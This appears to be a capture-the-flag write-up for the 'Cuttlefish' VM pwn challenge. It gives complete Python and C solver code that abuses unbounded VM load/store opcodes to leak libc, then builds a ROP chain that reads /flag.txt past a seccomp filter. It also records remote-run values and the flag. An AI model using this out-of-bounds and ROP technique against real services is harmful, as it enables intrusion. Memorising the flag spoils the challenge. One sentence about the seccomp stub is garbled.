# Cuttlefish

> **Standalone writeup.** This document contains the complete solution narrative, every solver
> source file, all recovered answers and verification values, and the final flag inline.
> No external workspace files are required to follow or reproduce the solution.
>
> **Recovered flag:** `BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}`

**Author:** devjr  
**Points:** 100  
**Flag:** `BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}`

## Description

A small virtual machine runs whatever program you feed it. There is no shell to pop — read the flag out of `/flag.txt` on the server.

- Service: `nc 20.207.193.56 9103`
- Attachment: the challenge handout `cuttlefish-handout.tar.gz` containing `cuttlefish`, `ld-linux-x86-64.so.2`, `libc.so.6`, and `README.txt`.

## Binary and runtime

`cuttlefish` is a 64-bit stripped PIE with NX, full RELRO (`BIND_NOW` + `GNU_RELRO`), and a stack canary. It is served with the handout's own Ubuntu GLIBC `2.35-0ubuntu3.19` (`libc.so.6`) and loader (`ld-linux-x86-64.so.2`).

`main` does the following:

1. Allocates a `0x800`-byte program buffer with `malloc`.
2. Sets `alarm(60)`.
3. Installs a seccomp filter (default action `KILL_THREAD`).
4. Reads a little-endian `u32` length (valid range `1..0x800`; otherwise prints `bad length`).
5. Reads exactly that many bytes into the buffer.
6. Prints `ink loaded. running.` and calls the interpreter at `0x1250` with the buffer and length.
7. Prints `done.` after the interpreter returns.

### Seccomp allowlist

`seccomp_init(0)` selects `SCMP_ACT_KILL_THREAD`; the only permitted syscalls are:

```text
0   read          1   write         2   open          3   close
5   fstat         8   lseek         9   mmap          11  munmap
12  brk           15  rt_sigreturn  60  exit          231 exit_group
257 openat        262 newfstatat
```

Notably `open`, `read`, and `write` are allowed. A shell is impossible (no `execve`), but a code-reuse chain can still read `/flag.txt`.

## VM layout and instruction set

The interpreter keeps its state in the current stack frame:

- `r0..r7` at `[rsp+0x00 .. rsp+0x38]`, initialized to 0.
- `mem[0..31]` at `[rsp+0x40 .. rsp+0x138]`, initialized to 0.
- `mem_base = rsp+0x40`.

The opcode byte must be in `0x10..0x41`; unhandled opcodes (and reaching the end of the buffer) terminate execution. Operand registers/indexes are selected by the low 3 bits (`regA`/`regB`) or low 5 bits (bounded memory index).

| Opcode | Mnemonic | Size | Semantics |
|---:|---|---:|---|
| `0x10` | `LOADI` | 10 | `reg[A] = imm64` (little-endian; `A = byte1 & 7`) |
| `0x11` | `MOV` | 3 | `reg[A] = reg[B]` |
| `0x12` | `ADD` | 3 | `reg[A] += reg[B]` |
| `0x13` | `SUB` | 3 | `reg[A] -= reg[B]` |
| `0x14` | `XOR` | 3 | `reg[A] ^= reg[B]` |
| `0x20` | `LOAD` | 3 | `reg[A] = mem[B & 0x1f]` |
| `0x21` | `STORE` | 3 | `mem[A & 0x1f] = reg[B]` |
| `0x30` | `LOAD_IND` | 3 | `reg[A] = *(u64*)(rsp + 0x40 + reg[B]*8)` |
| `0x31` | `STORE_IND` | 3 | `*(u64*)(rsp + 0x40 + reg[A]*8) = reg[B]` |
| `0x40` | `WRITE` | 2 | `write(1, &reg[A], 8)` |
| `0x41` | `READ` | 2 | `read_full(0, &reg[A], 8)` |

A machine-readable table is in the `vm_opcodes.json` entry in Appendix C.

## Vulnerability

`LOAD`/`STORE` mask the memory index with `0x1f`, but `LOAD_IND` (`0x30`) and `STORE_IND` (`0x31`) use the full 64-bit register as the index:

```text
effective_address = rsp + 0x40 + reg * 8
```

There is no bounds check. This gives 8-byte-granular out-of-bounds read/write relative to the VM frame, including the saved return address.

### Stack slots

Define `slot k = *(u64*)(rsp + 0x40 + k*8)`:

| Slot | Address | Contents |
|---:|---|---|
| 33 | `rsp+0x148` | stack canary |
| 34 | `rsp+0x150` | padding |
| 35 | `rsp+0x158` | saved `rbx` |
| 36 | `rsp+0x160` | saved `rbp` = `main`'s `rbp` = malloc'd program buffer |
| 37 | `rsp+0x168` | saved `r12` |
| 38 | `rsp+0x170` | saved `r13` |
| 39 | `rsp+0x178` | saved return address of the interpreter |
| 45 | `rsp+0x1a8` | `main`'s return address = libc base + `0x29d90` |

`main` reuses `rbp` as the program-buffer pointer, so slot 36 leaks the heap address of the `0x800`-byte buffer. Slot 45 holds the return site in `__libc_start_call_main` after `call rax` (`0x29d90` in the shipped libc).

## Solve flow

### 1. Leak heap buffer and libc base

The VM opens with `LOADI`/`LOAD_IND` for slot 36 and slot 45, then `WRITE` to emit each 8-byte pointer. Slot 45 minus `0x29d90` gives the libc base inside the VM:

```text
libc_base = leak45 - 0x29d90
```

The libc offsets are fixed because the exact runtime libc is shipped with the challenge.

### 2. Build the ROP chain in the stack

Using `LOADI`, `ADD`, and `STORE_IND` with a counter register (`r6`, starting at 39, incremented by a constant `1` register), the VM writes qwords over slots 39 and above. The canary (slot 33) and saved registers (slots 35–38) are untouched, so the interpreter's epilogue passes its canary check and returns into the chain.

Gadgets used (offsets into the shipped libc):

| Purpose | Offset |
|---|---:|
| `pop rdi ; ret` | `0x2a3e5` |
| `pop rsi ; ret` | `0x2be51` |
| `pop rdx ; pop rbx ; ret` | `0x90399` |
| `pop rax ; ret` | `0x45e40` |
| `syscall ; cmp rax,-4095 ; jae err ; ret` | `0x426e9` |
| `xchg edi, eax ; ret` | `0x164e3e` |

The syscall gadget is the body of `kill()`; on a successful syscall the unsigned error compare is not taken and it returns. `xchg edi, eax` moves the fd returned by `open` into `rdi`, so the chain does not assume a particular fd number.

The resulting raw-syscall chain is:

1. `read(0, buf+0x700, 0x20)` — receive the path string from stdin.
2. `open(path, 0, 0)` — returns the fd in `rax`.
3. `xchg edi, eax ; ret` — `rdi = fd`.
4. `read(fd, buf+0x600, 0x100)` — read the file.
5. `write(1, buf+0x600, 0x100)` — emit the file contents.
6. `exit(0)`.

All syscalls used (`0, 1, 2, 60`) are in the seccomp allowlist.

### 3. Deliver the payload

Input is `4-byte little-endian length + 854-byte VM program + /flag.txt\x00`. `main` consumes exactly the length-prefixed program, leaving the path bytes for the chain's `read(0, ...)`.

## Verification

The host's `libseccomp` is built against a newer glibc and cannot load with the shipped `libc.so.6`, so the `stub_seccomp.c` source in Appendix A builds a minimal the recovered `libseccomp.so.2` value that records the binary's rule list and installs an equivalent classic-BPF allowlist via `prctl`.

- `strace` confirmed the filter is really installed:
  `prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) = 0` and
  `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, ...) = 0`.
- 5/5 local socketpair runs (ASLR enabled) read `/etc/hostname` successfully.

Remote run against `20.207.193.56:9103`:

- Leaks raw hex: `a0e2082c5f630000902dfda46e7d0000`
  - `leak_buf  = 0x635f2c08e2a0`
  - `leak_libc = 0x7d6ea4fd2d90`
  - `libc_base = 0x7d6ea4fa9000`
- `open` returned fd 3; the chain read and wrote the flag:

```text
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

Details are recorded in the `remote_run.json` entry in Appendix C and the `flag_verification.txt` entry in Appendix C.

## Solve Scripts

The complete solve and verification source files are reproduced in Appendix A:

- `vm.py` — VM assembler and local runner using the shipped loader/libc.
- `exploit.py` — builds the 854-byte VM program that leaks the pointers and writes the ROP chain; `python3 exploit.py /etc/hostname` runs a local test.
- `final_client.py` — final remote client (`python3 final_client.py`), with `--local` socketpair self-test and optional `--host/--port`.
- `stub_seccomp.c` — minimal `libseccomp.so.2` stand-in used to enforce the real 14-syscall allowlist during local verification.

Rebuild the local seccomp stub and run the self-test from the challenge directory:

```bash
gcc -shared -fPIC -nostdlib -fno-stack-protector -O2 \
    -Wl,-soname,libseccomp.so.2 -o data/libseccomp.so.2 stub_seccomp.c
python3 final_client.py --local
python3 final_client.py
```

## Self-Contained Reproduction Guide

- **Final flag:** `BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}`
- **Solver/verification code:** included in Appendix A (`exploit.py`, `final_client.py`, `stub_seccomp.c`, `vm.py`).
- **Recovered answers and flags:** reproduced verbatim in Appendix B.
- **Extracted inputs/working values:** reproduced in Appendix C where textual and compact; large original challenge media/archives remain the original challenge handouts and are fully parsed by the included solver code.

The appendices are part of this writeup; nothing below depends on files outside this document.

## Appendix A — Complete Solver and Verification Source Code

The following source listings are complete. Paths such as `data/...`, `answers/...`, or `/tmp/...` inside the code are working-directory locations used during the original run; every algorithm, constant, table, and parsing step is included here.

### `scripts/exploit.py`

````python
"""Cuttlefish exploit: OOB VM load/store -> stack ROP -> read /flag.txt.

The VM's indirect LOAD/STORE opcodes (0x30/0x31) index the frame as
[rsp+0x40 + reg*8] without bounds checks.  Slot 39 is the saved return
address of the interpreter; slot 36 holds main's rbp (the malloc'd program
buffer) and slot 45 holds a libc return address (libc base + 0x29d90).

A tiny VM program leaks those pointers, computes the libc base at runtime,
and writes a raw-syscall ROP chain over slot 39 into the stack.  The chain
reads the path string from stdin, opens it, reads the file, writes it to
stdout, and exits.  All syscalls used (0, 1, 2, 60) are in the binary's
seccomp allowlist.
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from vm import ins, run, payload  # noqa: E402

# Shipped Ubuntu GLIBC 2.35-0ubuntu3.19 offsets
OFF_LIBC_LEAK = 0x29D90   # return address inside __libc_start_call_main
POP_RDI = 0x2A3E5         # pop rdi ; ret
POP_RSI = 0x2BE51         # pop rsi ; ret
POP_RDX_RBX = 0x90399     # pop rdx ; pop rbx ; ret
POP_RAX = 0x45E40         # pop rax ; ret
SYSCALL = 0x426E9         # syscall ; cmp rax,-4095 ; jae err ; ret
XCHG_EAX_EDI = 0x164E3E   # xchg edi, eax ; ret  (open fd -> rdi)

BUF_PATH_OFF = 0x700      # scratch inside the 0x800-byte program buffer
BUF_OUT_OFF = 0x600


def build_program():
    p = bytearray()

    def emit(x):
        p.extend(x)

    def loadi(r, v):
        emit(ins("LOADI", r, v))

    def mov(a, b):
        emit(ins("MOV", a, b))

    def add(a, b):
        emit(ins("ADD", a, b))

    def sub(a, b):
        emit(ins("SUB", a, b))

    def store_inc():
        # write r1 to the current stack slot in r6, then advance r6 by r2
        emit(ins("STORE_IND", 6, 1))
        emit(ins("ADD", 6, 2))

    # ---- leak phase -----------------------------------------------------
    # slot 36 = saved rbp = main's rbp = malloc'd program-buffer pointer
    loadi(0, 36)
    emit(ins("LOAD_IND", 1, 0))
    emit(ins("WRITE", 1))
    mov(3, 1)                                   # r3 = program buffer
    # slot 45 = libc return address (libc_base + 0x29d90)
    loadi(0, 45)
    emit(ins("LOAD_IND", 1, 0))
    emit(ins("WRITE", 1))
    loadi(5, OFF_LIBC_LEAK)
    sub(1, 5)                                   # r1 = libc base
    mov(4, 1)                                   # r4 = libc base

    # ---- chain builder setup -------------------------------------------
    loadi(6, 39)                                # r6 = return-address slot
    loadi(2, 1)                                 # r2 = slot increment

    def gadget(off):
        loadi(1, off)
        add(1, 4)
        store_inc()

    pop_rdi = lambda: gadget(POP_RDI)
    pop_rsi = lambda: gadget(POP_RSI)
    pop_rdx = lambda: gadget(POP_RDX_RBX)
    pop_rax = lambda: gadget(POP_RAX)
    syscall = lambda: gadget(SYSCALL)
    xchg = lambda: gadget(XCHG_EAX_EDI)

    def const(v):
        loadi(1, v)
        store_inc()

    def pathp():
        loadi(1, BUF_PATH_OFF)
        add(1, 3)
        store_inc()

    def outp():
        loadi(1, BUF_OUT_OFF)
        add(1, 3)
        store_inc()

    # read(0, buf+0x700, 0x20) -- receive the path string from stdin
    pop_rdi(); const(0)
    pop_rsi(); pathp()
    pop_rdx(); const(0x20); const(0xDEAD)
    pop_rax(); const(0)
    syscall()

    # open(path, 0, 0) -> fd in rax
    pop_rdi(); pathp()
    pop_rsi(); const(0)
    pop_rdx(); const(0); const(0xDEAD)
    pop_rax(); const(2)
    syscall()

    # rdi = fd (fd-agnostic, no assumption that open returns 3)
    xchg()

    # read(fd, buf+0x600, 0x100)
    pop_rsi(); outp()
    pop_rdx(); const(0x100); const(0xDEAD)
    pop_rax(); const(0)
    syscall()

    # write(1, buf+0x600, 0x100)
    pop_rdi(); const(1)
    pop_rsi(); outp()
    pop_rdx(); const(0x100); const(0xDEAD)
    pop_rax(); const(1)
    syscall()

    # exit(0)
    pop_rdi(); const(0)
    pop_rax(); const(60)
    syscall()

    return bytes(p)


if __name__ == "__main__":
    path = sys.argv[1].encode() if len(sys.argv) > 1 else b"/etc/hostname"
    prog = build_program()
    print(f"program size: {len(prog)} bytes", file=sys.stderr)
    out, err, rc = run(prog, extra=path + b"\x00", timeout=8)
    print("rc:", rc, "stderr:", err[:200], file=sys.stderr)
    body = out.split(b"ink loaded. running.\n", 1)[-1]
    if len(body) >= 16:
        print("leak_buf :", hex(struct.unpack_from("<Q", body, 0)[0]))
        print("leak_libc:", hex(struct.unpack_from("<Q", body, 8)[0]))
        print("file data:", repr(body[16:]))
    else:
        print("raw output:", repr(out))
````

### `scripts/final_client.py`

````python
"""Final Cuttlefish client.

Sends the 4-byte length + VM bytecode, followed by the path string that the
ROP chain's read(0, ...) consumes, then prints the leaks and file contents.

Usage:
    python3 scripts/final_client.py                 # remote 20.207.193.56:9103
    python3 scripts/final_client.py --local         # 5x socketpair self-test
    python3 scripts/final_client.py --host H --port P
"""
import os
import struct
import sys
import socket
import subprocess

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from exploit import build_program  # noqa: E402
from vm import payload, DATA_DIR  # noqa: E402

HOST = "20.207.193.56"
PORT = 9103
FLAG_PATH = b"/flag.txt\x00"


def make_payload(path=FLAG_PATH):
    prog = build_program()
    return payload(prog) + path


def parse(out):
    """Return (file_output, body_after_16_byte_leaks)."""
    marker = b"ink loaded. running.\n"
    i = out.find(marker)
    if i < 0:
        return None, out
    body = out[i + len(marker):]
    if len(body) < 16:
        return None, body
    return body[16:], body


def local_socket_test(path=b"/etc/hostname\x00"):
    """Emulate the remote TCP service with a socketpair."""
    a, b = socket.socketpair()
    p = subprocess.Popen(
        ["./ld-linux-x86-64.so.2", "--library-path", ".", "./cuttlefish"],
        cwd=DATA_DIR,
        stdin=b.fileno(),
        stdout=b.fileno(),
        stderr=subprocess.DEVNULL,
        close_fds=True,
        pass_fds=(b.fileno(),),
    )
    b.close()
    a.sendall(make_payload(path))
    a.shutdown(socket.SHUT_WR)
    chunks = []
    a.settimeout(8)
    while True:
        try:
            d = a.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        chunks.append(d)
    a.close()
    p.wait(timeout=5)
    return b"".join(chunks), p.returncode


def remote_exploit(host=HOST, port=PORT, path=FLAG_PATH):
    s = socket.create_connection((host, port), timeout=10)
    s.sendall(make_payload(path))
    s.shutdown(socket.SHUT_WR)
    chunks = []
    s.settimeout(10)
    while True:
        try:
            d = s.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        chunks.append(d)
    s.close()
    return b"".join(chunks)


def main(argv):
    if argv and argv[0] == "--local":
        for i in range(5):
            out, rc = local_socket_test()
            data, body = parse(out)
            leaks = body[:16].hex() if len(body) >= 16 else None
            print(f"run {i}: rc={rc} len={len(out)} leaks={leaks} data={data[:40] if data else None!r}")
        return

    host, port = HOST, PORT
    if "--host" in argv:
        host = argv[argv.index("--host") + 1]
    if "--port" in argv:
        port = int(argv[argv.index("--port") + 1])

    out = remote_exploit(host, port)
    data, body = parse(out)
    print("raw len", len(out))
    if len(body) >= 16:
        print("leak_buf ", hex(struct.unpack_from("<Q", body, 0)[0]))
        print("leak_libc", hex(struct.unpack_from("<Q", body, 8)[0]))
    print("DATA", data.split(b"\x00", 1)[0] if data is not None else None)


if __name__ == "__main__":
    main(sys.argv[1:])
````

### `scripts/stub_seccomp.c`

````c
/* Minimal libseccomp.so.2 stand-in used only for local verification.
 *
 * The challenge binary links against libseccomp and installs a 14-syscall
 * allowlist before running the VM.  The shipped glibc 2.35 cannot load the
 * host's libseccomp (pulled against GLIBC_ABI_DT_RELR), so this stub records
 * seccomp_rule_add() calls and installs an equivalent classic-BPF allowlist
 * itself via prctl(), letting the exploit be tested under the real syscall
 * restrictions.
 *
 * Build:
 *   gcc -shared -fPIC -nostdlib -fno-stack-protector -O2 \
 *       -Wl,-soname,libseccomp.so.2 -o data/libseccomp.so.2 scripts/stub_seccomp.c
 */
typedef unsigned short u16;
typedef unsigned char u8;
typedef unsigned int u32;

struct sock_filter { u16 code; u8 jt; u8 jf; u32 k; };
struct sock_fprog { u16 len; struct sock_filter *filter; };

static int allowed[64];
static int nallowed;
static long ctxmem;

void *seccomp_init(unsigned int a) { nallowed = 0; return &ctxmem; }

int seccomp_rule_add(void *c, unsigned int a, int nr, unsigned int n, ...) {
    if (nallowed < 64) allowed[nallowed++] = nr;
    return 0;
}

static inline long sc5(long nr, long a, long b, long c, long d, long e) {
    register long r10 __asm__("r10") = d;
    register long r8  __asm__("r8")  = e;
    long ret;
    __asm__ volatile("syscall"
        : "=a"(ret)
        : "a"(nr), "D"(a), "S"(b), "d"(c), "r"(r10), "r"(r8)
        : "rcx", "r11", "memory");
    return ret;
}

int seccomp_load(void *c) {
    struct sock_filter f[2 * 64 + 2];
    int i = 0, j;
    f[i++] = (struct sock_filter){0x20, 0, 0, 0};            /* ld nr */
    for (j = 0; j < nallowed; j++) {
        f[i++] = (struct sock_filter){0x15, 0, 1, (u32)allowed[j]}; /* jeq nr */
        f[i++] = (struct sock_filter){0x06, 0, 0, 0x7fff0000u};     /* allow */
    }
    f[i++] = (struct sock_filter){0x06, 0, 0, 0};            /* kill */
    struct sock_fprog p;
    p.len = (u16)i;
    p.filter = f;
    sc5(157, 38, 1, 0, 0, 0);                 /* PR_SET_NO_NEW_PRIVS */
    sc5(157, 22, 2, (long)&p, 0, 0);          /* PR_SET_SECCOMP, FILTER */
    return 0;
}

int seccomp_release(void *c) { return 0; }
````

### `scripts/vm.py`

````python
"""Cuttlefish VM assembler and local runner.

The VM state is 8 registers (r0..r7) and 32 memory slots (mem[0..31])
addressed relative to a frame on the stack.  Every instruction starts with
one opcode byte; most have two operand bytes (low 3 bits are the register
index, low 5 bits for bounded memory indices).
"""
import os
import struct
import subprocess

HERE = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.path.normpath(os.path.join(HERE, "..", "data"))

OP = {
    "LOADI": 0x10,
    "MOV": 0x11,
    "ADD": 0x12,
    "SUB": 0x13,
    "XOR": 0x14,
    "LOAD": 0x20,
    "STORE": 0x21,
    "LOAD_IND": 0x30,
    "STORE_IND": 0x31,
    "WRITE": 0x40,
    "READ": 0x41,
}


def ins(op, *args):
    """Assemble a single VM instruction."""
    o = OP[op]
    if op == "LOADI":                      # LOADI regA, imm64          (10 bytes)
        a, imm = args
        return bytes([o, a & 7]) + struct.pack("<Q", imm & (2**64 - 1))
    if op in ("WRITE", "READ"):            # WRITE/READ regA            (2 bytes)
        return bytes([o, args[0] & 7])
    if op == "LOAD":                       # LOAD regA, mem[idx&0x1f]   (3 bytes)
        a, idx = args
        return bytes([o, a & 7, idx & 0x1F])
    if op == "STORE":                      # STORE mem[idx&0x1f], regB  (3 bytes)
        idx, b = args
        return bytes([o, idx & 0x1F, b & 7])
    if op in ("LOAD_IND", "STORE_IND", "MOV", "ADD", "SUB", "XOR"):
        a, b = args
        return bytes([o, a & 7, b & 7])
    raise ValueError(op)


def payload(program):
    """4-byte little-endian length prefix + bytecode expected by main()."""
    return struct.pack("<I", len(program)) + program


def run(program, extra=b"", exe_dir=DATA_DIR, timeout=5):
    """Run the challenge locally with the shipped loader/libc (and test stub)."""
    cmd = ["./ld-linux-x86-64.so.2", "--library-path", ".", "./cuttlefish"]
    p = subprocess.run(
        cmd,
        cwd=exe_dir,
        input=payload(program) + extra,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )
    return p.stdout, p.stderr, p.returncode


if __name__ == "__main__":
    # Stack-layout sanity check: slots 39, 45, 36 -> PIE ret, libc ret, buf ptr.
    prog = b""
    for idx in (39, 45, 36):
        prog += ins("LOADI", 0, idx) + ins("LOAD_IND", 1, 0) + ins("WRITE", 1)
    out, err, rc = run(prog)
    body = out.split(b"ink loaded. running.\n", 1)[-1]
    print("rc", rc, "stderr", err[:200])
    for i in range(0, len(body) // 8 * 8, 8):
        print(i // 8, hex(struct.unpack_from("<Q", body, i)[0]))
````


## Appendix B — Complete Recovered Answers, Flags, and Canonical Values

Every recovered answer/flag file used by this challenge is reproduced below verbatim (except the human-readable answer index, which is represented by the actual answer files and the narrative above).

### `answers/flag.txt`

````text
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
````


## Appendix C — Extracted Inputs, Metadata, and Working Values

The following textual input files, extracted metadata, solution structures, and notes are included verbatim so the writeup is self-contained. Byte-identical copies are shown once per path; large binary challenge handouts are not expanded into the text, but their complete parsing and recovery logic is in Appendix A.

### `data/README.txt`

````text
CUTTLEFISH
nc <host> <port>

Files: the challenge binary (cuttlefish) and the exact runtime libc it is served with.
Run locally with the shipped libc:
  ./ld-linux-x86-64.so.2 --library-path . ./cuttlefish
````

### `data/binary_info.json`

````json
{
  "binary": "cuttlefish",
  "size": 14400,
  "type": "ELF 64-bit LSB PIE executable (x86-64), dynamically linked, stripped",
  "sha256": "57afbc54c10b1094c244d27edcce5ad70d41080e9b9dc91869fb900efe401592",
  "protections": {
    "pie": true,
    "nx": true,
    "stack_canary": true,
    "relro": "full",
    "bind_now": true,
    "stripped": true
  },
  "runtime": {
    "loader": "ld-linux-x86-64.so.2",
    "loader_sha256": "51ef4809d4bef7f5f3a521c2c5af682cd777554a52c3ddd7b1be3f492eca0ad1",
    "libc": "libc.so.6",
    "libc_version": "Ubuntu GLIBC 2.35-0ubuntu3.19",
    "libc_sha256": "fd9f181227edf8dbfa188b23bb67266f54af7682955073d019144609f41a6536",
    "handout_sha256": "1a8c8ba86e7a485b1bea408644320999c1616bd229e8e052dd9f6242120d2f5e"
  },
  "input_protocol": {
    "length": "u32 little-endian, 1..0x800; otherwise prints 'bad length'",
    "program": "exactly length bytes of VM bytecode",
    "limits": "alarm(60); data segment is 0x800 bytes"
  },
  "seccomp": {
    "default_action": "SCMP_ACT_KILL_THREAD (0x00000000)",
    "allow_action": "SCMP_ACT_ALLOW (0x7fff0000)",
    "allowed_syscalls": {
      "0": "read",
      "1": "write",
      "2": "open",
      "3": "close",
      "5": "fstat",
      "8": "lseek",
      "9": "mmap",
      "11": "munmap",
      "12": "brk",
      "15": "rt_sigreturn",
      "60": "exit",
      "231": "exit_group",
      "257": "openat",
      "262": "newfstatat"
    }
  },
  "service": {
    "host": "20.207.193.56",
    "port": 9103,
    "alarm_seconds": 60
  }
}
````

### `data/vm_opcodes.json`

````json
{
  "vm_state": {
    "registers": "r0..r7 at [rsp+0x00 .. rsp+0x38], 64-bit, initialized to 0",
    "memory": "mem[0..31] at [rsp+0x40 .. rsp+0x138], 64-bit, initialized to 0",
    "mem_base": "rsp+0x40",
    "opcode_check": "opcode-0x10 must be <= 0x31 (valid range 0x10..0x41); unhandled opcodes and rbx >= length terminate",
    "operand_encoding": "byte1 = regA (low 3 bits); byte2 = regB (low 3 bits) or bounded mem index (low 5 bits)"
  },
  "instructions": {
    "0x10": {
      "mnemonic": "LOADI",
      "size": 10,
      "encoding": "10 <regA> <imm64 little-endian>",
      "semantics": "reg[A] = imm64"
    },
    "0x11": {
      "mnemonic": "MOV",
      "size": 3,
      "encoding": "11 <regA> <regB>",
      "semantics": "reg[A] = reg[B]"
    },
    "0x12": {
      "mnemonic": "ADD",
      "size": 3,
      "encoding": "12 <regA> <regB>",
      "semantics": "reg[A] += reg[B]"
    },
    "0x13": {
      "mnemonic": "SUB",
      "size": 3,
      "encoding": "13 <regA> <regB>",
      "semantics": "reg[A] -= reg[B]"
    },
    "0x14": {
      "mnemonic": "XOR",
      "size": 3,
      "encoding": "14 <regA> <regB>",
      "semantics": "reg[A] ^= reg[B]"
    },
    "0x20": {
      "mnemonic": "LOAD",
      "size": 3,
      "encoding": "20 <regA> <idx>",
      "semantics": "reg[A] = mem[idx & 0x1f]  (bounded)"
    },
    "0x21": {
      "mnemonic": "STORE",
      "size": 3,
      "encoding": "21 <idx> <regB>",
      "semantics": "mem[idx & 0x1f] = reg[B]  (bounded)"
    },
    "0x30": {
      "mnemonic": "LOAD_IND",
      "size": 3,
      "encoding": "30 <regA> <regB>",
      "semantics": "reg[A] = *(u64*)(rsp + 0x40 + reg[B]*8)  (NO bounds check; 64-bit index)"
    },
    "0x31": {
      "mnemonic": "STORE_IND",
      "size": 3,
      "encoding": "31 <regA> <regB>",
      "semantics": "*(u64*)(rsp + 0x40 + reg[A]*8) = reg[B]  (NO bounds check; 64-bit index)"
    },
    "0x40": {
      "mnemonic": "WRITE",
      "size": 2,
      "encoding": "40 <regA>",
      "semantics": "write(1, &reg[A], 8)"
    },
    "0x41": {
      "mnemonic": "READ",
      "size": 2,
      "encoding": "41 <regA>",
      "semantics": "read_full(0, &reg[A], 8)  (loops until 8 bytes)"
    }
  },
  "stack_slots": {
    "formula": "slot k = *(u64*)(rsp + 0x40 + k*8)",
    "33": "stack canary (rsp+0x148)",
    "34": "padding (rsp+0x150)",
    "35": "saved rbx (rsp+0x158)",
    "36": "saved rbp (rsp+0x160) = main's rbp = malloc'd program buffer pointer",
    "37": "saved r12 (rsp+0x168)",
    "38": "saved r13 (rsp+0x170)",
    "39": "saved return address of the VM interpreter (rsp+0x178)",
    "45": "main's return address (rsp+0x1a8) = libc base + 0x29d90"
  }
}
````

### `notes/flag_verification.txt`

````text
challenge=Cuttlefish
target=20.207.193.56:9103
attachment_sha256=1a8c8ba86e7a485b1bea408644320999c1616bd229e8e052dd9f6242120d2f5e
cuttlefish_sha256=57afbc54c10b1094c244d27edcce5ad70d41080e9b9dc91869fb900efe401592
libc_version=Ubuntu GLIBC 2.35-0ubuntu3.19
libc_sha256=fd9f181227edf8dbfa188b23bb67266f54af7682955073d019144609f41a6536
oob_primitive=opcodes 0x30/0x31: [rsp+0x40+reg*8] with 64-bit unbounded index
return_slot=39
buf_leak_slot=36
libc_leak_slot=45
libc_leak_offset=0x29d90
remote_leak_buf=0x635f2c08e2a0
remote_leak_libc=0x7d6ea4fd2d90
remote_libc_base=0x7d6ea4fa9000
remote_program_size=854
local_selftest=5/5 socketpair runs against /etc/hostname under enforced seccomp allowlist
flag=BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
````

### `notes/remote_run.json`

````json
{
  "challenge": "Cuttlefish",
  "target": "20.207.193.56:9103",
  "payload": {
    "length_prefix": 854,
    "length_prefix_hex": "56030000",
    "program_size": 854,
    "trailing_bytes": "/flag.txt\\u0000"
  },
  "leaks_raw_hex": "a0e2082c5f630000902dfda46e7d0000",
  "leak_buf": "0x635f2c08e2a0",
  "leak_libc": "0x7d6ea4fd2d90",
  "libc_leak_offset": "0x29d90",
  "libc_base": "0x7d6ea4fa9000",
  "scratch_path": "0x635f2c08e9a0",
  "scratch_out": "0x635f2c08e8a0",
  "flag": "BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}"
}
````
